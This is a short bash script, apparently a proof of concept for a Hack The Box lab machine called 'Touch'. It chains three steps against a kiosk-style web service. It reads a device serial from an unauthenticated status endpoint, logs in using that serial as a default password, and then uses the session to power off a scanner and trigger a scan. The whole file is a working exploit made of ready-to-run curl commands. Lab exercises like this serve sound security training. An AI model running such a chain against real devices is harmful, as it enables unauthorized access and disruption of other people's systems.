#!/usr/bin/env bash
# Authorized-lab PoC for HTB Touch: serial leak, default login, scanner-off error.
set -eu
IP="${1:?usage: kiosk_escape.sh <target-ip>}"
BASE="http://${IP}:8443"
JAR="$(mktemp)"

echo "[*] Serial: $(curl -s --max-time 15 "${BASE}/api/status" \
  | python3 -c 'import sys,json; print(json.load(sys.stdin)["serial"])')"

SERIAL="$(curl -s --max-time 15 "${BASE}/api/status" \
  | python3 -c 'import sys,json; print(json.load(sys.stdin)["serial"])')"

LOC="$(curl -s -o /dev/null -w '%{redirect_url}' --max-time 15 -c "$JAR" \
  -X POST -d "password=${SERIAL}" "${BASE}/login")"
echo "[+] Login redirect: ${LOC}"

echo "[*] Power off: $(curl -s --max-time 15 -b "$JAR" -X POST \
  -H 'Content-Type: application/json' -d '{"powered":false}' \
  "${BASE}/api/scanner/power")"

echo "[+] Scan trigger: $(curl -s --max-time 15 -b "$JAR" -X POST \
  -H 'Content-Length: 0' "${BASE}/api/scan" | head -c 200)"

rm -f "$JAR"
